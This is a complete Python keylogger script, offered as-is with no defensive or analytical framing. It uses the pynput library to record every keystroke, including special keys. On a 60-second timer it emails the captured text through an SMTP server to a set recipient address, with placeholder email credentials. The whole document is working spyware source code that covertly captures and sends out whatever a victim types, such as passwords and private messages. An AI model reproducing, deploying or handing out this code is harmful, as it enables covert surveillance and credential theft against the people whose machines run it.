from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

# Email Settings
EMAIL_ORIGIN = "your_email@domain.com"
EMAIL_DESTINATION = "recipient@domain.com"
EMAIL_SUBJECT = "Captured data from keylogger"
PASSWORD_EMAIL = "your_password"

# Global variable initialization
log = ""

def send_email():
    """Envia o log capturado por email a cada 60 segundos."""
    global log
    
    # If there is no data to send, simply reschedule
    if not log:
        Timer(60, send_email).start()
        return
    
    # Prepare message
    msg = MIMEText(log)
    msg["Subject"] = EMAIL_SUBJECT
    msg["From"] = EMAIL_ORIGIN
    msg["To"] = EMAIL_DESTINATION
    
    # Send email
    try:
        server = smtplib.SMTP("smtp.dominio.com", 587)
        server.starttls()
        server.login(EMAIL_ORIGIN, PASSWORD_EMAIL)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print("Error sending email:", e)
    
    # Clear log and reschedule
    log = ""
    Timer(60, send_email).start()

def on_press(key):
    """Captures pressed keys and adds them to the log."""
    global log
    
    try:
        # Normal characters (letters, numbers, symbols)
        log += key.char
    except AttributeError:
        # Special keys
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log = log[:-1]  # Remove last character
        elif key == keyboard.Key.tab:
            log += "\t"
        else:
            # Other special keys (Shift, Ctrl, Alt, etc.)
            log += f"[{key.name}]"

# Start listener and automatic sending
with keyboard.Listener(on_press=on_press) as listener:
    send_email()  # Starts the sending cycle
    listener.join()